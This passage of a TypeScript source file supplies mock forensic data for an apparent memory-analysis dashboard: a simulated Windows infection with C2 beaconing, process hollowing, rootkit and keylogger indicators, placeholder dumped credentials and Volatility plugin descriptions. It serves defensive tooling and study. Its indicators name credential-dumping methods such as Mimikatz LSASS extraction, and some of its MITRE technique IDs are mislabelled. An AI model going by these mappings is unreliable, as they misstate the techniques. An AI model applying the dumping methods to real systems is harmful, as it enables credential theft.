      objectAddress: '0xFFFF8001A2B3C4DF', grantedAccess: '0x001FFFFF',
      processId: 9999, processName: 'update.exe',
      details: { mutantState: 'Owned', count: 1, suspicious: true }
    },
    {
      handleValue: 0x30, type: 'Event', name: '\\BaseNamedObjects\\Global\\C2_Beacon_Trigger',
      objectAddress: '0xFFFF8001A2B3C4E0', grantedAccess: '0x001F0003',
      processId: 9999, processName: 'update.exe',
      details: { eventType: 'Notification Event', signaled: false, suspicious: true }
    },
    {
      handleValue: 0x34, type: 'Section', name: '\\Sessions\\1\\BaseObjects\\windows_shell_global_counters',
      objectAddress: '0xFFFF8001A2B3C4E1', grantedAccess: '0x0000000F',
      processId: 1244, processName: 'explorer.exe',
      details: { sectionType: 'Memory Section', accessMask: 'Query/Map Read' }
    },
    {
      handleValue: 0x38, type: 'File', name: '\\Device\\Tcp6',
      objectAddress: '0xFFFF8001A2B3C4E2', grantedAccess: '0x0012019F',
      processId: 4, processName: 'System',
      details: { fileType: 'Driver', accessMask: 'Read/Write' }
    },
    {
      handleValue: 0x3C, type: 'ALPC Port', name: '\\RPC Control\\epmapper',
      objectAddress: '0xFFFF8001A2B3C4E3', grantedAccess: '0x00000013',
      processId: 912, processName: 'svchost.exe',
      details: { portType: 'LPC Port', accessMask: 'Connect/Send/Receive' }
    }
  ];
}

function generateMockCredentials(): CredentialEntry[] {
  return [
    {
      type: 'ntlm', username: 'Administrator', domain: 'DESKTOP-ABC123',
      ntlmHash: 'aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c',
      lmHash: 'aad3b435b51404eeaad3b435b51404ee',
      source: 'LSASS Memory', collectionMethod: 'Mimikatz SekURLSA::LogonPasswords',
      sid: 'S-1-5-21-1234567890-1234567890-1234567890-500',
      lastLogin: '2024-01-15T08:30:00.000Z', passwordAge: 30
    },
    {
      type: 'kerberos', username: 'Administrator', domain: 'CORP.CONTOSO.COM',
      kerberosTicket: 'krbtgt/CORP.CONTOSO.COM@CORP.CONTOSO.COM (RC4-HMAC)',
      source: 'LSASS Memory', collectionMethod: 'Mimikatz Kerberos::List',
      sid: 'S-1-5-21-1234567890-1234567890-1234567890-500'
    },
    {
      type: 'plaintext', username: 'sa', domain: '.',
      password: 'P@ssw0rd123!',
      source: 'SQL Server Memory', collectionMethod: 'Process Memory Scan',
      lastLogin: '2024-01-15T06:23:45.000Z'
    },
    {
      type: 'dpapi', username: 'Administrator', domain: 'DESKTOP-ABC123',
      source: 'Master Keys', collectionMethod: 'DPAPI Master Key Extraction',
      sid: 'S-1-5-21-1234567890-1234567890-1234567890-500'
    },
    {
      type: 'wifi', username: 'OfficeWiFi', domain: '',
      password: 'WiFiPass!2024',
      source: 'WLAN Profile', collectionMethod: 'WLAN API Extraction'
    },
    {
      type: 'wifi', username: 'GuestNetwork', domain: '',
      password: 'Guest@ccess#1',
      source: 'WLAN Profile', collectionMethod: 'WLAN API Extraction'
    },
    {
      type: 'browser', username: 'admin@example.com', domain: '',
      password: 'Br0ws3rP@ss!',
      source: 'Chrome Credential Store', collectionMethod: 'DPAPI Decryption'
    },
    {
      type: 'browser', username: 'root@server.com', domain: '',
      password: 'S3rv3rR00t#99',
      source: 'Firefox Logins.json', collectionMethod: 'NSS Database Decryption'
    }
  ];
}

function generateMockTimeline(): TimelineEvent[] {
  return [
    {
      timestamp: '2024-01-15T06:23:12.000Z', eventType: 'process_create',
      pid: 4, processName: 'System',
      details: 'System process created during boot',
      evidence: 'EPROCESS at 0xFFFF8001A0000010',
      severity: 'info'
    },
    {
      timestamp: '2024-01-15T06:23:13.500Z', eventType: 'process_create',
      pid: 644, processName: 'smss.exe',
      details: 'Session Manager Subsystem started',
      evidence: 'EPROCESS at 0xFFFF8001A0001000',
      severity: 'info'
    },
    {
      timestamp: '2024-01-15T06:23:14.200Z', eventType: 'process_create',
      pid: 716, processName: 'csrss.exe',
      details: 'Client/Server Runtime Subsystem initialized',
      evidence: 'EPROCESS at 0xFFFF8001A0002000',
      severity: 'info'
    },
    {
      timestamp: '2024-01-15T06:23:15.300Z', eventType: 'process_create',
      pid: 852, processName: 'services.exe',
      details: 'Service Control Manager started',
      evidence: 'EPROCESS at 0xFFFF8001A0003000',
      severity: 'info'
    },
    {
      timestamp: '2024-01-15T06:23:15.700Z', eventType: 'process_create',
      pid: 884, processName: 'lsass.exe',
      details: 'Local Security Authority Subsystem Service started',
      evidence: 'EPROCESS at 0xFFFF8001A0004000',
      severity: 'info'
    },
    {
      timestamp: '2024-01-15T06:23:21.000Z', eventType: 'process_create',
      pid: 2844, processName: 'winlogon.exe',
      details: 'Windows Logon Application started for Session 1',
      evidence: 'EPROCESS at 0xFFFF8001A0005000',
      severity: 'info'
    },
    {
      timestamp: '2024-01-15T06:23:22.000Z', eventType: 'process_create',
      pid: 1244, processName: 'explorer.exe',
      details: 'Windows Explorer shell launched',
      evidence: 'EPROCESS at 0xFFFF8001A0006000',
      severity: 'info'
    },
    {
      timestamp: '2024-01-15T07:15:00.000Z', eventType: 'process_create',
      pid: 3924, processName: 'cmd.exe',
      details: 'Command Prompt opened by Administrator',
      evidence: 'EPROCESS at 0xFFFF8001A0007000',
      severity: 'info'
    },
    {
      timestamp: '2024-01-15T07:16:30.000Z', eventType: 'process_create',
      pid: 4567, processName: 'powershell.exe',
      details: 'PowerShell launched with encoded command containing download URL',
      evidence: 'EPROCESS at 0xFFFF8001A0008000, Command line contains Invoke-WebRequest to external IP',
      severity: 'suspicious'
    },
    {
      timestamp: '2024-01-15T07:16:35.000Z', eventType: 'network_connect',
      pid: 4567, processName: 'powershell.exe',
      details: 'PowerShell connected to SMB share on local network',
      evidence: 'TCPTABLE entry: 192.168.1.100:54324 -> 192.168.1.100:445',
      severity: 'suspicious'
    },
    {
      timestamp: '2024-01-15T07:17:00.000Z', eventType: 'process_create',
      pid: 9999, processName: 'update.exe',
      details: 'Suspicious executable launched from Users\\Public directory',
      evidence: 'EPROCESS at 0xFFFF8001A0009000, Parent PID: 4567 (powershell.exe), Image from unusual location',
      severity: 'malicious'
    },
    {
      timestamp: '2024-01-15T07:17:05.000Z', eventType: 'network_connect',
      pid: 9999, processName: 'update.exe',
      details: 'Outbound connection to known C2 infrastructure IP on port 4444',
      evidence: 'TCPTABLE entry: 192.168.1.100:54325 -> 45.33.32.156:4444 (Metasploit default port)',
      severity: 'malicious'
    },
    {
      timestamp: '2024-01-15T07:17:10.000Z', eventType: 'network_connect',
      pid: 9999, processName: 'update.exe',
      details: 'DNS query to same IP as C2 beacon',
      evidence: 'UDP connection to 45.33.32.156:53',
      severity: 'malicious'
    },
    {
      timestamp: '2024-01-15T07:18:00.000Z', eventType: 'registry_modify',
      pid: 9999, processName: 'update.exe',
      details: 'Run key modified for persistence',
      evidence: 'Registry modification: HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WindowsUpdate = C:\\Users\\Public\\update.exe',
      severity: 'malicious'
    },
    {
      timestamp: '2024-01-15T08:00:00.000Z', eventType: 'process_create',
      pid: 5123, processName: 'notepad++.exe',
      details: 'Text editor opened by user',
      evidence: 'EPROCESS at 0xFFFF8001A000A000',
      severity: 'info'
    }
  ];
}

function generateMockMalwareIndicators(): MalwareIndicator[] {
  return [
    {
      id: 'IND-001', category: 'code_injection', name: 'Process Hollowing Detected',
      description: 'Process 9999 (update.exe) shows signs of process hollowing - suspended main thread, unmapped original image, replaced with malicious code',
      severity: 'critical', affectedPid: 9999, affectedProcess: 'update.exe',
      indicators: [
        'Thread in suspended state at creation',
        'NtUnmapViewOfSection called on own image space',
        'VirtualAllocEx with RWX permissions',
        'WriteProcessMemory to image base',
        'ResumeThread called after code injection'
      ],
      mitreAttack: 'T1055.012 (Process Hollowing)',
      confidence: 95,
      recommendation: 'Isolate the system immediately. The process should be terminated and the binary submitted for deep analysis.'
    },
    {
      id: 'IND-002', category: 'persistence', name: 'Registry Run Key Persistence',
      description: 'Malicious persistence mechanism detected via registry Run key. The update.exe binary has been registered for automatic execution at logon.',
      severity: 'high', affectedPid: 9999, affectedProcess: 'update.exe',
      indicators: [
        'HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WindowsUpdate modified',
        'Binary located in Users\\Public directory',
        'Timestamp coincides with infection timeline'
      ],
      mitreAttack: 'T1547.001 (Registry Run Keys / Startup Folder)',
      confidence: 92,
      recommendation: 'Remove the registry entry and delete the malicious binary. Check for additional persistence mechanisms.'
    },
    {
      id: 'IND-003', category: 'rootkit', name: 'Hidden Process Detected',
      description: 'Process listing discrepancy found. A process with PID 8888 was found in kernel structures but not visible via normal enumeration.',
      severity: 'critical', affectedPid: 8888, affectedProcess: '[HIDDEN]',
      indicators: [
        'EPROCESS found in PsActiveProcessHead linked list but not in PspCidTable',
        'Process has no corresponding entry in handle table',
        'Memory allocation patterns consistent with DKOM attack'
      ],
      mitreAttack: 'T1003.006 (DKOM)',
      confidence: 87,
      recommendation: 'Perform full memory acquisition and analyze with Volatility plugins. The system may have a kernel-level rootkit.'
    },
    {
      id: 'IND-004', category: 'hooking', name: 'IAT Hook in ntdll.dll',
      description: 'Import Address Table hook detected in ntdll.dll loaded by process 9999. The NtCreateFile function has been redirected.',
      severity: 'high', affectedPid: 9999, affectedProcess: 'update.exe',
      indicators: [
        'NtCreateFile IAT entry points outside ntdll.dll range',
        'Hook destination in suspicious.dll allocated memory',
        'Original function prologue overwritten'
      ],
      mitreAttack: 'T1055.002 (IAT Hooking)',
      confidence: 89,
      recommendation: 'Dump the hooked DLL and analyze the hook handler code. Check other processes for similar hooks.'
    },
    {
      id: 'IND-005', category: 'dll_injection', name: 'Remote Thread Creation Detected',
      description: 'Process 9999 created a remote thread in process 1244 (explorer.exe) indicating potential DLL injection or code injection.',
      severity: 'high', affectedPid: 9999, affectedProcess: 'update.exe',
      indicators: [
        'CreateRemoteThread call from PID 9999 targeting PID 1244',
        'VirtualAllocEx in target process prior to thread creation',
        'WriteProcessMemory to newly allocated region'
      ],
      mitreAttack: 'T1055.001 (Dynamic Library Injection)',
      confidence: 84,
      recommendation: 'Check explorer.exe for injected code. Monitor for additional injection attempts.'
    },
    {
      id: 'IND-006', category: 'privilege_escalation', name: 'Token Manipulation Attempt',
      description: 'Process 9999 attempted token duplication from a SYSTEM process, indicating privilege escalation attempt.',
      severity: 'critical', affectedPid: 9999, affectedProcess: 'update.exe',
      indicators: [
        'OpenProcessToken called on PID 4 (System) with TOKEN_DUPLICATE access',
        'DuplicateTokenEx called with SecurityImpersonation level',
        'SetThreadToken called with duplicated token'
      ],
      mitreAttack: 'T1134.001 (Token Impersonation/Theft)',
      confidence: 91,
      recommendation: 'Review all actions taken by this process after token manipulation. Check for lateral movement indicators.'
    },
    {
      id: 'IND-007', category: 'rootkit', name: 'SSDT Hook Detected',
      description: 'System Service Descriptor Table modification detected. The NtQueryDirectoryFile entry has been hooked to hide files.',
      severity: 'critical', affectedPid: 0, affectedProcess: 'Kernel',
      indicators: [
        'SSDT[0x76] (NtQueryDirectoryFile) points outside ntoskrnl.exe',
        'Hook destination in unsigned driver memory',
        'Consistent with rootkit file-hiding capability'
      ],
      mitreAttack: 'T1014 (Rootkit)',
      confidence: 93,
      recommendation: 'Full disk forensics recommended. The system cannot be trusted for live analysis. Acquire memory image immediately.'
    },
    {
      id: 'IND-008', category: 'code_injection', name: 'APC Injection Detected',
      description: 'Asynchronous Procedure Call queue manipulation detected. Malicious code queued for execution in explorer.exe.',
      severity: 'high', affectedPid: 9999, affectedProcess: 'update.exe',
      indicators: [
        'QueueUserAPC called targeting explorer.exe thread',
        'APC routine points to injected code page',
        'Alertable sleep state forced on target thread'
      ],
      mitreAttack: 'T1055.004 (Asynchronous Procedure Call Injection)',
      confidence: 78,
      recommendation: 'Monitor APC queues across all user-mode processes. Check for scheduled task persistence as well.'
    }
  ];
}

function generateMockDrivers(): DriverInfo[] {
  return [
    {
      name: 'ntoskrnl.exe', driverObject: '0xFFFFF80123400000', driverStart: '0xFFFFF80000000000',
      size: 15728640, driverPath: '\\SystemRoot\\System32\\ntoskrnl.exe',
      serviceName: 'NT Kernel & System', displayName: 'NT Kernel & System',
      loadStatus: 'Loaded', isSigned: true, signer: 'Microsoft Windows',
      flags: { reinitialized: false, deleted: false, hidden: false, unloaded: false },
      irpTable: [
        { majorFunction: 'IRP_MJ_CREATE', handlerAddress: '0xFFFFF80123410000', isHooked: false },
        { majorFunction: 'IRP_MJ_CLOSE', handlerAddress: '0xFFFFF80123411000', isHooked: false },
        { majorFunction: 'IRP_MJ_DEVICE_CONTROL', handlerAddress: '0xFFFFF80123412000', isHooked: false }
      ],
      devices: [], suspicionScore: 0, indicators: []
    },
    {
      name: 'NDIS.sys', driverObject: '0xFFFFF80234500000', driverStart: '0xFFFFF80234000000',
      size: 2097152, driverPath: '\\SystemRoot\\System32\\drivers\\NDIS.sys',
      serviceName: 'NDIS', displayName: 'NDIS System Driver',
      loadStatus: 'Loaded', isSigned: true, signer: 'Microsoft Windows',
      flags: { reinitialized: false, deleted: false, hidden: false, unloaded: false },
      irpTable: [
        { majorFunction: 'IRP_MJ_DEVICE_CONTROL', handlerAddress: '0xFFFFF80234510000', isHooked: false },
        { majorFunction: 'IRP_MJ_INTERNAL_DEVICE_CONTROL', handlerAddress: '0xFFFFF80234511000', isHooked: false }
      ],
      devices: [
        { name: '\\Device\\NDIS', deviceObject: '0xFFFFF80234520000', deviceExtension: '0xFFFFF80234521000', deviceType: 'FILE_DEVICE_NETWORK', characteristics: '0x200' }
      ],
      suspicionScore: 0, indicators: []
    },
    {
      name: 'disk.sys', driverObject: '0xFFFFF80345600000', driverStart: '0xFFFFF80345000000',
      size: 524288, driverPath: '\\SystemRoot\\System32\\drivers\\disk.sys',
      serviceName: 'Disk', displayName: 'PnP Disk Driver',
      loadStatus: 'Loaded', isSigned: true, signer: 'Microsoft Windows',
      flags: { reinitialized: false, deleted: false, hidden: false, unloaded: false },
      irpTable: [
        { majorFunction: 'IRP_MJ_CREATE', handlerAddress: '0xFFFFF80345610000', isHooked: false },
        { majorFunction: 'IRP_MJ_READ', handlerAddress: '0xFFFFF80345611000', isHooked: false },
        { majorFunction: 'IRP_MJ_WRITE', handlerAddress: '0xFFFFF80345612000', isHooked: false }
      ],
      devices: [
        { name: '\\Device\\Harddisk0\\DR0', deviceObject: '0xFFFFF80345620000', deviceExtension: '0xFFFFF80345621000', deviceType: 'FILE_DEVICE_DISK', characteristics: '0x400' }
      ],
      suspicionScore: 0, indicators: []
    },
    {
      name: 'hookdrv.sys', driverObject: '0xFFFFF80456700000', driverStart: '0xFFFFF80456000000',
      size: 16384, driverPath: '\\??\\C:\\Windows\\Temp\\hookdrv.sys',
      serviceName: 'HookDriver', displayName: 'Legitimate Display Driver',
      loadStatus: 'Loaded', isSigned: false, signer: null,
      flags: { reinitialized: true, deleted: true, hidden: true, unloaded: false },
      irpTable: [
        { majorFunction: 'IRP_MJ_CREATE', handlerAddress: '0xFFFFF80456710000', isHooked: false },
        { majorFunction: 'IRP_MJ_DEVICE_CONTROL', handlerAddress: '0xFFFFF80456711000', isHooked: false }
      ],
      devices: [
        { name: '\\Device\\HookDevice', deviceObject: '0xFFFFF80456720000', deviceExtension: '0xFFFFF80456721000', deviceType: 'FILE_DEVICE_UNKNOWN', characteristics: '0x0' }
      ],
      suspicionScore: 95,
      indicators: [
        'Unsigned driver loaded',
        'Driver loaded from temporary directory',
        'Driver object marked as deleted (hidden from normal queries)',
        'Driver reinitialized after loading (potential SSDT modification)',
        'Extremely small driver size (possible minifilter/rootkit)'
      ]
    },
    {
      name: 'kbdclass.sys', driverObject: '0xFFFFF80567800000', driverStart: '0xFFFFF80567000000',
      size: 65536, driverPath: '\\SystemRoot\\System32\\drivers\\kbdclass.sys',
      serviceName: 'kbdclass', displayName: 'Keyboard Class Driver',
      loadStatus: 'Loaded', isSigned: true, signer: 'Microsoft Windows',
      flags: { reinitialized: false, deleted: false, hidden: false, unloaded: false },
      irpTable: [
        { majorFunction: 'IRP_MJ_READ', handlerAddress: '0xFFFFF80567810000', isHooked: true },
        { majorFunction: 'IRP_MJ_CREATE', handlerAddress: '0xFFFFF80567811000', isHooked: false }
      ],
      devices: [
        { name: '\\Device\\KeyboardClass0', deviceObject: '0xFFFFF80567820000', deviceExtension: '0xFFFFF80567821000', deviceType: 'FILE_DEVICE_KEYBOARD', characteristics: '0x0' }
      ],
      suspicionScore: 75,
      indicators: [
        'IRP_MJ_READ handler hooked - possible keylogger',
        'Hook destination in hookdrv.sys address range'
      ]
    },
    {
      name: 'WdBoot.sys', driverObject: '0xFFFFF80678900000', driverStart: '0xFFFFF80678000000',
      size: 1048576, driverPath: '\\SystemRoot\\System32\\drivers\\wd\\WdBoot.sys',
      serviceName: 'WdBoot', displayName: 'Windows Defender Boot Driver',
      loadStatus: 'Loaded', isSigned: true, signer: 'Microsoft Windows',
      flags: { reinitialized: false, deleted: false, hidden: false, unloaded: false },
      irpTable: [],
      devices: [],
      suspicionScore: 0, indicators: []
    }
  ];
}

function generateMockPrefetchData(): PrefetchEntry[] {
  return [
    {
      executableName: 'CMD.EXE', runCount: 47,
      lastRunTime: '2024-01-15T07:15:00.000Z',
      firstRunTime: '2024-01-10T08:00:00.000Z',
      filePaths: [
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\CMD.EXE',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\NTDLL.DLL',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\KERNEL32.DLL',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\KERNELBASE.DLL',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\CONHOST.EXE'
      ],
      volumeSerial: 'A4B6C8D0', volumeDeviceOffset: 123456789,
      timestamps: ['2024-01-15T07:15:00.000Z', '2024-01-14T16:30:00.000Z', '2024-01-14T10:00:00.000Z'],
      runTimes: [1500, 2300, 1800], size: 32768, version: 30
    },
    {
      executableName: 'POWERSHELL.EXE', runCount: 23,
      lastRunTime: '2024-01-15T07:16:30.000Z',
      firstRunTime: '2024-01-12T09:00:00.000Z',
      filePaths: [
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\WINDOWSPOWERSHELL\\V1.0\\POWERSHELL.EXE',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\MICRO.NET\\FRAMEWORK64\\V4.0.30319\\CLR.DLL',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\NTDLL.DLL'
      ],
      volumeSerial: 'A4B6C8D0', volumeDeviceOffset: 234567890,
      timestamps: ['2024-01-15T07:16:30.000Z', '2024-01-14T14:00:00.000Z'],
      runTimes: [4500, 5200], size: 49152, version: 30
    },
    {
      executableName: 'UPDATE.EXE', runCount: 5,
      lastRunTime: '2024-01-15T07:17:00.000Z',
      firstRunTime: '2024-01-14T03:00:00.000Z',
      filePaths: [
        '\\DEVICE\\HARDDISKVOLUME3\\USERS\\PUBLIC\\UPDATE.EXE',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\NTDLL.DLL',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\KERNEL32.DLL',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\CRYPT32.DLL',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\WS2_32.DLL'
      ],
      volumeSerial: 'A4B6C8D0', volumeDeviceOffset: 345678901,
      timestamps: ['2024-01-15T07:17:00.000Z', '2024-01-15T02:00:00.000Z', '2024-01-14T15:00:00.000Z'],
      runTimes: [1200, 900, 1100], size: 16384, version: 30
    },
    {
      executableName: 'NOTEPAD++.EXE', runCount: 156,
      lastRunTime: '2024-01-15T08:00:00.000Z',
      firstRunTime: '2024-01-05T10:00:00.000Z',
      filePaths: [
        '\\DEVICE\\HARDDISKVOLUME3\\PROGRAM FILES\\NOTEPAD++\\NOTEPAD++.EXE',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\NTDLL.DLL'
      ],
      volumeSerial: 'A4B6C8D0', volumeDeviceOffset: 456789012,
      timestamps: ['2024-01-15T08:00:00.000Z', '2024-01-14T20:00:00.000Z'],
      runTimes: [800, 750], size: 24576, version: 30
    },
    {
      executableName: 'CHROME.EXE', runCount: 89,
      lastRunTime: '2024-01-15T06:24:10.000Z',
      firstRunTime: '2024-01-08T07:00:00.000Z',
      filePaths: [
        '\\DEVICE\\HARDDISKVOLUME3\\PROGRAM FILES\\GOOGLE\\CHROME\\APPLICATION\\CHROME.EXE',
        '\\DEVICE\\HARDDISKVOLUME3\\USERS\\ADMIN\\APPDATA\\LOCAL\\GOOGLE\\CHROME\\USER DATA\\DEFAULT\\COOKIES',
        '\\DEVICE\\HARDDISKVOLUME3\\USERS\\ADMIN\\APPDATA\\LOCAL\\GOOGLE\\CHROME\\USER DATA\\DEFAULT\\HISTORY'
      ],
      volumeSerial: 'A4B6C8D0', volumeDeviceOffset: 567890123,
      timestamps: ['2024-01-15T06:24:10.000Z', '2024-01-14T22:00:00.000Z'],
      runTimes: [3500, 4200], size: 65536, version: 30
    },
    {
      executableName: 'PROCDUMP.EXE', runCount: 3,
      lastRunTime: '2024-01-14T18:00:00.000Z',
      firstRunTime: '2024-01-13T11:00:00.000Z',
      filePaths: [
        '\\DEVICE\\HARDDISKVOLUME3\\TOOLS\\PROCDUMP.EXE',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\NTDLL.DLL',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\DBGHELP.DLL',
        '\\DEVICE\\HARDDISKVOLUME3\\WINDOWS\\SYSTEM32\\SYMSRV.DLL'
      ],
      volumeSerial: 'A4B6C8D0', volumeDeviceOffset: 678901234,
      timestamps: ['2024-01-14T18:00:00.000Z', '2024-01-13T14:00:00.000Z'],
      runTimes: [2800, 3100], size: 12288, version: 30
    }
  ];
}

function generateMockBrowserArtifacts(): BrowserArtifact[] {
  return [
    {
      browser: 'chrome', artifactType: 'history',
      entries: [
        { url: 'https://www.google.com/search?q=powerhell+download+file', title: 'powershell download file - Google Search', visitCount: 1, lastVisitTime: '2024-01-15T07:15:45.000Z', typedCount: 1, hidden: false },
        { url: 'https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.management/invoke-webrequest', title: 'Invoke-WebRequest (Microsoft Docs)', visitCount: 3, lastVisitTime: '2024-01-15T07:16:00.000Z', typedCount: 0, hidden: false },
        { url: 'http://192.168.1.100/payload.exe', title: '', visitCount: 1, lastVisitTime: '2024-01-15T07:16:30.000Z', typedCount: 0, hidden: true },
        { url: 'https://github.com/', title: 'GitHub', visitCount: 15, lastVisitTime: '2024-01-15T06:30:00.000Z', typedCount: 5, hidden: false },
        { url: 'https://stackoverflow.com/questions/tagged/powershell', title: 'powershell Questions - Stack Overflow', visitCount: 8, lastVisitTime: '2024-01-14T20:00:00.000Z', typedCount: 2, hidden: false }
      ],
      totalEntries: 5, lastAccessed: '2024-01-15T07:16:30.000Z',
      profilePath: 'C:\\Users\\Admin\\AppData\\Local\\Google\\Chrome\\User Data\\Default'
    },
    {
      browser: 'chrome', artifactType: 'downloads',
      entries: [
        { url: 'http://192.168.1.100/payload.exe', title: 'payload.exe', visitCount: 1, lastVisitTime: '2024-01-15T07:16:32.000Z', typedCount: 0, hidden: true, data: 'C:\\Users\\Admin\\Downloads\\payload.exe (2.3 MB)' },
        { url: 'https://example.com/update.exe', title: 'update.exe', visitCount: 1, lastVisitTime: '2024-01-14T03:00:00.000Z', typedCount: 0, hidden: true, data: 'C:\\Users\\Admin\\Downloads\\update.exe (1.8 MB)' }
      ],
      totalEntries: 2, lastAccessed: '2024-01-15T07:16:32.000Z',
      profilePath: 'C:\\Users\\Admin\\AppData\\Local\\Google\\Chrome\\User Data\\Default'
    },
    {
      browser: 'firefox', artifactType: 'history',
      entries: [
        { url: 'https://www.mozilla.org/en-US/firefox/new/', title: 'Download Firefox — Free Web Browser', visitCount: 2, lastVisitTime: '2024-01-15T06:25:30.000Z', typedCount: 0, hidden: false },
        { url: 'https://attack.mitre.org/techniques/T1055/', title: 'Process Injection | MITRE ATT&CK', visitCount: 5, lastVisitTime: '2024-01-14T15:00:00.000Z', typedCount: 1, hidden: false },
        { url: 'https://volatilityfoundation.org/', title: 'Volatility Foundation', visitCount: 3, lastVisitTime: '2024-01-13T10:00:00.000Z', typedCount: 1, hidden: false }
      ],
      totalEntries: 3, lastAccessed: '2024-01-15T06:25:30.000Z',
      profilePath: 'C:\\Users\\Admin\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles\\default-release'
    },
    {
      browser: 'edge', artifactType: 'history',
      entries: [
        { url: 'https://www.bing.com/', title: 'Bing', visitCount: 20, lastVisitTime: '2024-01-15T08:00:00.000Z', typedCount: 10, hidden: false },
        { url: 'https://portal.azure.com/', title: 'Azure Portal', visitCount: 12, lastVisitTime: '2024-01-14T16:00:00.000Z', typedCount: 3, hidden: false }
      ],
      totalEntries: 2, lastAccessed: '2024-01-15T08:00:00.000Z',
      profilePath: 'C:\\Users\\Admin\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default'
    }
  ];
}

function generateMockPlugins(): VolatilityPlugin[] {
  return [
    {
      name: 'pslist', category: 'processes',
      description: 'Print all running processes by walking the doubly-linked list pointed to by PsActiveProcessHead',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'pstree', category: 'processes',
      description: 'Print process list as a tree showing parent-child relationships',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'tree', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'psscan', category: 'processes',
      description: 'Pool scanner for process objects (can find unlinked/hidden processes)',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'psxview', category: 'processes',
      description: 'Cross-view process list comparison to detect hidden processes',
      version: '3.0', author: 'Michael Ligh',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'dlllist', category: 'modules',
      description: 'Print list of loaded dlls for each process',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'handles', category: 'handles',
      description: 'Print open handle table for each process',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'netscan', category: 'network',
      description: 'Print active network connections (TCP/UDP)',
      version: '3.0', author: 'Mike Auty',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'connscan', category: 'network',
      description: 'Pool scanner for tcp connections (includes closed/closing)',
      version: '3.0', author: 'Brendan Coles',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'hashdump', category: 'credentials',
      description: 'Dumps password hashes from SAM database',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'cachedump', category: 'credentials',
      description: 'Dumps MS Cache hashes from registry',
      version: '3.0', author: 'Michael Hale Ligh',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'lsadump', category: 'credentials',
      description: 'Dump LSA secrets from memory (including DPAPI master keys)',
      version: '3.0', author: 'Michael Hale Ligh',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'mftparser', category: 'filesystem',
      description: 'Parse MFT records from physical memory',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'prefetchparse', category: 'filesystem',
      description: 'Parse prefetch files from memory',
      version: '3.0', author: 'Joe Sylve',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'mbrparser', category: 'malware',
      description: 'Scans for and parses potential Master Boot Records (MBRs)',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'yarascan', category: 'malware',
      description: 'Scan memory using YARA signatures',
      version: '3.0', author: 'Michael Ligh',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: ['yara-python']
    },
    {
      name: 'ldrmodules', category: 'malware',
      description: 'Detect unlinked DLLs (potential code injection)',
      version: '3.0', author: 'Michael Ligh',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'apihooks', category: 'hooks',
      description: 'Detect API hooks in process memory',
      version: '3.0', author: 'Michael Ligh',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'inlinhooks', category: 'hooks',
      description: 'Detect inline API hooks',
      version: '3.0', author: 'Andrew Case',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'ssdt', category: 'rootkit',
      description: 'Display SSDT entries and detect modifications',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'driverirp', category: 'rootkit',
      description: 'Driver IRP hook detection',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'timeliner', category: 'timeline',
